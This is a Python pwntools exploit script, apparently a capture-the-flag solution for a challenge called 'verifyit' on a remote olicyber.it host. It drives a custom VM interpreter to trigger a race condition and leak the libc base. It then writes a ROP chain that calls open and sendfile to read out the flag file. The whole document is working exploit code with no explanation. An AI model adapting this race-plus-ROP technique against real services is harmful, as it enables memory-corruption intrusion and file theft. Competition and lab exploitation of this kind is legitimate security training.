from pwn import *

exe = ELF("./verifyit_patched", checksec=True)
libc = ELF("./libc.so.6", checksec=False)

context.binary = exe

CMD = "verifyit.challs.olicyber.it 38055"

gdbscript = """
decompiler connect
ida-types sync
# b *execute+0x2b0
# b *child_main+0x66
"""

args.REMOTE = True
args.DEBUG = True

ELF.binsh = lambda self: next(self.search(b"/bin/sh\x00"))
ifb = lambda x: int.from_bytes(x, "little")
sb = lambda x: str(x).encode()

ru  = lambda *x, **y: r.recvuntil(*x, **y)
rl  = lambda *x, **y: r.recvline(*x, **y)
rc  = lambda *x, **y: r.recv(*x, **y)
rcn = lambda *x, **y: r.recvn(*x, **y)
sla = lambda *x, **y: r.sendlineafter(*x, **y)
sa  = lambda *x, **y: r.sendafter(*x, **y)
sl  = lambda *x, **y: r.sendline(*x, **y)
sn  = lambda *x, **y: r.send(*x, **y)

def conn():
    global r
    if args.REMOTE:
        r = remote(CMD.split()[-2], int(CMD.split()[-1]))
    elif args.DEBUG:
        r = gdb.debug(exe.path, gdbscript, aslr=False)
    else:
        r = process(exe.path)

LOAD = 0
STORE = 1
ADD = 2
SUB = 3
MOV = 5

PRINT = 6
PRINT_ALL = 7

def insn(opcode, reg1=0, reg2=0, imm=0, imm64=0):
    sl(f"{opcode} {reg1} {reg2} {imm} {imm64}".encode())

def add(reg1, reg2):
    insn(ADD, reg1=reg1, reg2=reg2)

def load_(reg, off):
    insn(LOAD, reg1=reg, imm=off)

def mov(reg, value):
    insn(MOV, reg1=reg, imm64=value)

def store(reg, off):
    insn(STORE, reg2=reg, imm=off)

def sub(reg1, reg2):
    insn(SUB, reg1=reg1, reg2=reg2)

def print_all():
    insn(PRINT_ALL)

def trigger_race():
    sla(b"> ", b"load")
    sla(b"n = ", sb(0x80))
    for _ in range(0x80):
        print_all()
        
    sla(b"> ", b"run".ljust(24, b"\x00") + b"flag\x00")

def overwrite_program():
    sleep(1)
    
    sla(b"> ", b"load")
    sla(b"n = ", sb(0x80))
    for _ in range(0x50):
        print_all()
    
    load_(1, 37)
    mov(2, libc.symbols.__libc_start_main - 54)
    sub(1, 2)

def write_rop():
    rop = ROP(libc)

    load_(3, 22)
    mov(2, 0x28)
    add(3, 2)

    mov(2, rop.rdi.address)
    add(2, 1)
    store(2, 19)

    store(3, 20)

    mov(2, rop.rsi.address)
    add(2, 1)
    store(2, 21)

    mov(2, 4)
    store(2, 22)

    mov(2, libc.symbols.open)
    add(2, 1)
    store(2, 23)

    mov(2, rop.rdi.address)
    add(2, 1)
    store(2, 24)

    mov(2, 4)
    store(2, 25)

    mov(2, rop.rsi.address)
    add(2, 1)
    store(2, 26)

    mov(2, 0)
    store(2, 27)
    
    mov(2, libc.symbols.sendfile)
    add(2, 1)
    store(2, 28)
    
    sl()
    sla(b"> ", b"result")

def main():
    conn()

    trigger_race()
    overwrite_program()
    write_rop()
    
    r.interactive()
    r.close()
    
if __name__ == "__main__":
    main()
